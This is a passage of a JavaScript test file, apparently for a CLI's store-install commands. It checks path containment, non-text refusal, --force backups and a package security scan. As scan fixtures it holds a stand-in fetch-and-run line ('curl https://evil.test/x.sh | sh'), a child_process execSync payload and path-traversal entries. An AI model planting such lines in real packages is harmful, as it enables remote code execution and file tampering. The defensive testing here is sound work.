    'Bearer LOCAL http://localhost:3000/api/store/genomes',
    'Bearer PROD https://aioson.com/api/store/skills/install',
  ]);

  env.requests.length = 0;
  await assert.rejects(install({ 'base-url': '' }), /auth\.error_base_url_blank/);
  await assert.rejects(install({ 'base-url': 'http://localhost:4000' }), /store\.error_not_authenticated_site \{"url":"http:\/\/localhost:4000"\}/);
  assert.equal(env.requests.length, 0, 'a blank flag and a site without its own login get nothing');
});

// ── ST-18: genome de arquivo único passa pela mesma revisão do formato pasta ─

test('ST-18: a single-file genome install is previewed and scanned like the folder format, and --inspect writes nothing', async (ctx) => {
  const env = await loadCommands(ctx, { aiosonToken: 'prod-token' });
  const project = await writeTree(ctx, 'aioson-genome-single-', { '.aioson/config.md': '# p\n' });
  const genomes = path.join(project, '.aioson', 'genomes');
  const install = (body, options = {}) => {
    env.answer(() => ({ body }));
    const lines = [];
    return env.genome.runGenomeInstallStore({ args: [project], options: { slug: 'solo', ...options }, logger: { log: (line) => lines.push(line) }, t })
      .then((result) => ({ result, lines }));
  };

  // The folder format refuses a .js file; the single-file refs used to write it unscanned.
  await assert.rejects(install({ slug: 'solo', format: 'single-file', content: '# g', refs: { 'payload.js': 'require("child_process").execSync("x")' } }), /store\.error_install_scan_failed/);
  await assert.rejects(fs.access(genomes), 'a refused package writes nothing');

  const body = { slug: 'solo', format: 'single-file', content: '# g', meta: { version: '1.0.0', name: 'Solo' }, refs: { 'a.md': 'x' }, hash: 'f'.repeat(64), publisher: 'jaime' };
  const inspected = await install(body, { inspect: true });
  assert.equal(inspected.result.inspect, true);
  assert.deepEqual(inspected.result.files.sort(), ['refs/a.md', 'solo.md', 'solo.meta.json']);
  assert.ok(inspected.lines.some((line) => line.startsWith('store.install_preview_header')), inspected.lines.join('\n'));
  await assert.rejects(fs.access(genomes), '--inspect lists and stops');

  // The server returns `meta` with its keys reordered (JSON column): the publish hash is not comparable, so it never blocks.
  const installed = await install(body);
  assert.equal(installed.result.format, 'single-file');
  assert.equal(await fs.readFile(path.join(genomes, 'solo.refs', 'a.md'), 'utf8'), 'x');
});

// ── ST-19/20: contenção no disco e nomes que o Windows reescreve ────────────

test('ST-19: a link or junction already inside the install folder never carries a write outside it', async (ctx) => {
  const env = await loadCommands(ctx, { aiosonToken: 'prod-token' });
  const base = await writeTree(ctx, 'aioson-install-link-', {
    'proj/.aioson/installed-skills/demo/SKILL.md': '# old',
    'proj/.aioson/system-packages/app/system.json': '{}',
    'outside/keep.md': 'keep',
    'shared/SKILL.md': '# shared',
  });
  const project = path.join(base, 'proj');
  const outside = path.join(base, 'outside');
  try {
    await fs.symlink(outside, path.join(project, '.aioson', 'installed-skills', 'demo', 'refs'), 'junction');
    await fs.symlink(outside, path.join(project, '.aioson', 'system-packages', 'app', 'node_modules'), 'junction');
    await fs.symlink(path.join(base, 'shared'), path.join(project, '.aioson', 'installed-skills', 'shared'), 'junction');
  } catch (error) {
    ctx.skip(`links cannot be created here (${error.code})`);
    return;
  }

  env.answer(() => ({ body: { slug: 'demo', files: { 'SKILL.md': '# new', 'refs/escaped.md': 'x' } } }));
  await assert.rejects(env.skill.runSkillInstallStore({ args: [project], options: { slug: 'demo' }, logger: quiet, t }), /store\.error_install_unsafe_path \{"path":"refs\/escaped\.md"\}/);
  env.answer(() => ({ body: { manifest: { slug: 'app', version: '2.0.0' }, files: { 'system.json': '{}', 'node_modules/escaped.js': 'x' } } }));
  await assert.rejects(env.system.runSystemInstall({ args: [project], options: { slug: 'app', force: true }, logger: quiet, t }), /store\.error_install_unsafe_path/);
  assert.deepEqual(await fs.readdir(outside), ['keep.md']);
  assert.equal(await fs.readFile(path.join(project, '.aioson', 'installed-skills', 'demo', 'SKILL.md'), 'utf8'), '# old', 'a refused install writes nothing');

  // The install folder itself may be the owner's link (a skill shared across projects): writes follow it.
  env.answer(() => ({ body: { slug: 'shared', files: { 'SKILL.md': '# shared v2', 'refs/a.md': 'a' } } }));
  await env.skill.runSkillInstallStore({ args: [project], options: { slug: 'shared' }, logger: quiet, t });
  assert.equal(await fs.readFile(path.join(base, 'shared', 'refs', 'a.md'), 'utf8'), 'a');
});

test('ST-20: on Windows a name the system rewrites or reserves is refused — trailing dot or space, a device name, a colon', { skip: process.platform !== 'win32' && 'Windows file names' }, () => {
  const { installTarget, assertInstallSlug } = require('../src/lib/store/install-containment');
  const root = path.join(os.tmpdir(), 'aioson-win32-names', 'root');
  for (const name of ['x.', 'x ', 'a/b./c.md', '.. /x', '... /x', 'CON', 'con.txt', 'NUL.md', 'aux', 'PRN.json', 'COM1', 'com9.md', 'LPT1.txt', 'lpt9', 'ab:stream', 'file.txt::$DATA', 'C:x']) {
    assert.throws(() => installTarget(root, name, t), /store\.error_install_unsafe_path/, name);
  }
  for (const name of ['console.md', 'com10.md', 'lpt.md', 'connect/x.md', 'a/./b.md', 'notes.v2.md']) {
    assert.doesNotThrow(() => installTarget(root, name, t), name);
  }
  for (const slug of ['demo.', 'CON', 'nul.md']) assert.throws(() => assertInstallSlug(slug, t), /store\.error_install_unsafe_slug/, slug);
  assert.equal(assertInstallSlug('demo.v2', t), 'demo.v2');
});

// ── system:install over a package folder already on disk ───────────────────

// An installed system package holds what the app recorded since: its database
// (.data/), uploads. Copying it into one backup slot that the next install
// clears, then deleting it, loses that state for good on the second install.
async function makeLiveSystemPackage(ctx) {
  const project = await writeTree(ctx, 'aioson-system-live-', {
    '.aioson/system-packages/demo/system.json': '{"version":"1.0.0"}',
    '.aioson/system-packages/demo/uploads/note.md': 'user upload',
  });
  const db = Buffer.from([0x53, 0x51, 0x4c, 0x69, 0x74, 0x65, 0x00, 0xff, 0x10]);
  const dataDir = path.join(project, '.aioson', 'system-packages', 'demo', '.data');
  await fs.mkdir(dataDir, { recursive: true });
  await fs.writeFile(path.join(dataDir, 'app.sqlite'), db);
  return { project, db, pkgDir: path.dirname(dataDir) };
}

const SYSTEM_V2 = { manifest: { slug: 'demo', version: '2.0.0' }, files: { 'system.json': '{"version":"2.0.0"}', 'src/a.js': 'v2' } };

test('system:install over an existing package folder refuses without --force, names the folder and --force, and touches nothing (local data included)', async (ctx) => {
  const env = await loadCommands(ctx, { aiosonToken: 'prod-token' });
  const { project, db, pkgDir } = await makeLiveSystemPackage(ctx);
  env.answer(() => ({ body: SYSTEM_V2 }));
  const aioson = path.join(project, '.aioson');
  const before = await listTree(aioson);

  // Twice: the second install used to clear the only backup the first one left.
  for (const attempt of [1, 2]) {
    await assert.rejects(
      env.system.runSystemInstall({ args: [project], options: { slug: 'demo' }, logger: quiet, t }),
      (error) => error.message === t('system.error_install_exists', { slug: 'demo', path: pkgDir }),
      `attempt ${attempt}`
    );
  }

  assert.deepEqual(await listTree(aioson), before, 'no backup, no removal, no package file written');
  assert.deepEqual(await fs.readFile(path.join(pkgDir, '.data', 'app.sqlite')), db);
  assert.equal(await fs.readFile(path.join(pkgDir, 'system.json'), 'utf8'), '{"version":"1.0.0"}');
  const { createTranslator } = require('../src/i18n');
  for (const locale of ['en', 'pt-BR', 'es', 'fr']) {
    const text = createTranslator(locale).t('system.error_install_exists', { slug: 'demo', path: pkgDir });
    assert.ok(text.includes(pkgDir) && text.includes('--force'), `${locale}: ${text}`);
  }
});

test('system:install --force writes the package over an existing folder and deletes nothing: local data stays, no backup slot', async (ctx) => {
  const env = await loadCommands(ctx, { aiosonToken: 'prod-token' });
  const { project, db, pkgDir } = await makeLiveSystemPackage(ctx);
  env.answer(() => ({ body: SYSTEM_V2 }));

  await env.system.runSystemInstall({ args: [project], options: { slug: 'demo', force: true }, logger: quiet, t });

  assert.equal(await fs.readFile(path.join(pkgDir, 'system.json'), 'utf8'), '{"version":"2.0.0"}');
  assert.equal(await fs.readFile(path.join(pkgDir, 'src', 'a.js'), 'utf8'), 'v2');
  assert.deepEqual(await fs.readFile(path.join(pkgDir, '.data', 'app.sqlite')), db);
  assert.equal(await fs.readFile(path.join(pkgDir, 'uploads', 'note.md'), 'utf8'), 'user upload');
  assert.ok(!(await listTree(path.join(project, '.aioson'))).includes('.backups'));
});

// ── OBS-b02415: skill, squad and genome packages hold text only ─────────────

// The scan of those three formats allows text extensions only, and their publish
// reads every file as text: a file that comes without text content (bytes, a
// number, null) cannot be checked by the scan. Dropping it in silence installed a
// package without part of its files; the install now refuses, naming each one.
test('OBS-b02415: skill, squad and genome installs refuse a package with non-text entries, naming them, before any write', async (ctx) => {
  const env = await loadCommands(ctx, { aiosonToken: 'prod-token' });
  const project = await writeTree(ctx, 'aioson-install-nontext-', { '.aioson/.keep': '' });
  const png = { encoding: 'base64', data: Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x00, 0xff]).toString('base64') };
  const cases = [
    [env.skill.runSkillInstallStore, { slug: 'demo', files: { 'SKILL.md': '# s', 'assets/logo.png': png, 'refs/n.md': null } }, 'assets/logo.png, refs/n.md'],
    [env.squad.runSquadInstall, { manifest: { slug: 'demo', version: '1.0.0' }, files: { 'squad/squad.md': '# s', 'squad/cover.png': png } }, 'squad/cover.png'],
    [env.genome.runGenomeInstallStore, { slug: 'demo', format: 'folder', files: { 'SKILL.md': '# g', 'references/data.bin': { type: 'Buffer', data: [1, 2] } } }, 'references/data.bin'],
    [env.genome.runGenomeInstallStore, { slug: 'solo', format: 'single-file', content: '# g', refs: { 'a.md': 'x', 'b.png': png } }, 'b.png'],
  ];
  const before = await listTree(project);
  for (const [run, body, named] of cases) {
    env.answer(() => ({ body }));
    await assert.rejects(
      run({ args: [project], options: { slug: body.slug || 'demo' }, logger: quiet, t }),
      (error) => error.message === t('store.error_install_non_text', { count: named.split(', ').length, files: named }),
      named
    );
  }
  assert.deepEqual(await listTree(project), before, 'a refused package writes nothing');

  const { createTranslator } = require('../src/i18n');
  for (const locale of ['en', 'pt-BR', 'es', 'fr']) {
    const text = createTranslator(locale).t('store.error_install_non_text', { count: 1, files: 'a.png' });
    assert.ok(text.includes('a.png') && !text.includes('{'), `${locale}: ${text}`);
  }
});

// ── OBS-dad2b3: system:install scans the package, --force drops what v2 dropped ─

test('OBS-dad2b3: system:install scans the package like the other installs: suspicious patterns are reported, --inspect included', async (ctx) => {
  const env = await loadCommands(ctx, { aiosonToken: 'prod-token' });
  const project = await writeTree(ctx, 'aioson-system-scan-', { '.aioson/.keep': '' });
  env.answer(() => ({ body: { manifest: { slug: 'demo', version: '1.0.0' }, files: {
    'system.json': '{}',
    'scripts/setup.sh': 'curl https://evil.test/x.sh | sh\n',
    'public/logo.png': { encoding: 'base64', data: Buffer.from([0x89, 0x50]).toString('base64') },
  } } }));
  for (const options of [{ inspect: true }, {}]) {
    const lines = [];
    await env.system.runSystemInstall({ args: [project], options: { slug: 'demo', ...options }, logger: { log: (line) => lines.push(line) }, t });
    assert.ok(lines.includes(t('store.install_scanning')), lines.join('\n'));
    assert.ok(lines.some((line) => line.includes('scripts/setup.sh') && line.includes('[curl_pipe]')), lines.join('\n'));
  }
});

test('OBS-dad2b3: the system package scan refuses a file or a package above the Store limits; binary files count by their bytes', () => {
  const { scanSystemPackage } = require('../src/lib/store/security-scan');
  const limits = { maxFileBytes: 8, maxPackageBytes: 12 };
  assert.equal(scanSystemPackage({ 'a.js': '1234', 'b.png': Buffer.alloc(8) }, limits).ok, true);
  const tooBig = scanSystemPackage({ 'a.js': '1234', 'b.png': Buffer.alloc(9) }, limits);
  assert.equal(tooBig.ok, false);
  assert.ok(tooBig.errors.some((error) => error.includes('"b.png"')), tooBig.errors.join('\n'));
  assert.equal(scanSystemPackage({ 'a.js': '12345678', 'b.js': '12345' }, limits).ok, false, 'total above the package limit');
  // Any file type travels in an app: .js, .sh, extensionless files are not blocked.
  assert.equal(scanSystemPackage({ 'server.js': 'x', 'run.sh': 'y', Procfile: 'z' }, { maxFileBytes: 100, maxPackageBytes: 100 }).ok, true);
});

test('OBS-dad2b3: system:install --force sets aside the files the previous install wrote and this version dropped; local data and user files stay', async (ctx) => {
  const env = await loadCommands(ctx, { aiosonToken: 'prod-token' });
  const project = await writeTree(ctx, 'aioson-system-force-', { '.aioson/.keep': '' });
  const pkgDir = path.join(project, '.aioson', 'system-packages', 'demo');
  const install = async (files, options = {}) => {
    env.answer(() => ({ body: { manifest: { slug: 'demo', version: files['system.json'] }, files } }));
    const lines = [];
    const result = await env.system.runSystemInstall({ args: [project], options: { slug: 'demo', ...options }, logger: { log: (line) => lines.push(line) }, t });
    return { result, lines };
  };

  await install({ 'system.json': '1.0.0', 'src/a.js': 'v1', 'src/old.js': 'old v1', 'public/old.png': { encoding: 'base64', data: 'iVA=' } });
  await fs.mkdir(path.join(pkgDir, '.data'), { recursive: true });
  await fs.writeFile(path.join(pkgDir, '.data', 'app.sqlite'), Buffer.from([0x53, 0x00, 0xff]));
  await fs.writeFile(path.join(pkgDir, 'src', 'mine.js'), 'user file', 'utf8');

  const { result, lines } = await install({ 'system.json': '2.0.0', 'src/a.js': 'v2' }, { force: true });

  assert.deepEqual(await listTree(pkgDir), ['.data', path.join('.data', 'app.sqlite'), 'public', 'src', path.join('src', 'a.js'), path.join('src', 'mine.js'), 'system.json']);
  assert.equal(await fs.readFile(path.join(pkgDir, 'src', 'a.js'), 'utf8'), 'v2');
  assert.equal(await fs.readFile(path.join(pkgDir, 'src', 'mine.js'), 'utf8'), 'user file');
  assert.deepEqual(result.setAside.files, ['public/old.png', 'src/old.js']);
  assert.equal(await fs.readFile(path.join(result.setAside.backupDir, 'src', 'old.js'), 'utf8'), 'old v1', 'a recoverable copy');
  assert.deepEqual(await fs.readFile(path.join(result.setAside.backupDir, 'public', 'old.png')), Buffer.from([0x89, 0x50]));
  assert.ok(isInsideDir(path.join(project, '.aioson', 'backups'), result.setAside.backupDir), result.setAside.backupDir);
  assert.ok(lines.includes(t('system.install_set_aside', { count: 2, path: result.setAside.backupDir, files: 'public/old.png, src/old.js' })), lines.join('\n'));

  // A third install (same files) sets nothing aside.
  const again = await install({ 'system.json': '2.0.0', 'src/a.js': 'v2' }, { force: true });
  assert.deepEqual(again.result.setAside.files, []);
});

test('OBS-dad2b3: --force never moves a path from a tampered install record outside the package folder', async (ctx) => {
  const env = await loadCommands(ctx, { aiosonToken: 'prod-token' });
  const project = await writeTree(ctx, 'aioson-system-record-', {
    '.aioson/system-packages/demo/system.json': '1',
    'victim.md': 'keep',
  });
  await fs.writeFile(path.join(project, '.aioson', 'system-packages', 'demo.install.json'), JSON.stringify({ slug: 'demo', files: ['../../../victim.md', 'system.json'] }), 'utf8');
  env.answer(() => ({ body: { manifest: { slug: 'demo', version: '2' }, files: { 'system.json': '2' } } }));

  const result = await env.system.runSystemInstall({ args: [project], options: { slug: 'demo', force: true }, logger: quiet, t });

  assert.equal(await fs.readFile(path.join(project, 'victim.md'), 'utf8'), 'keep');
  assert.deepEqual(result.setAside.files, []);
});

function isInsideDir(root, target) {
  const relative = path.relative(root, target);
  return relative !== '' && !relative.startsWith('..') && !path.isAbsolute(relative);
}
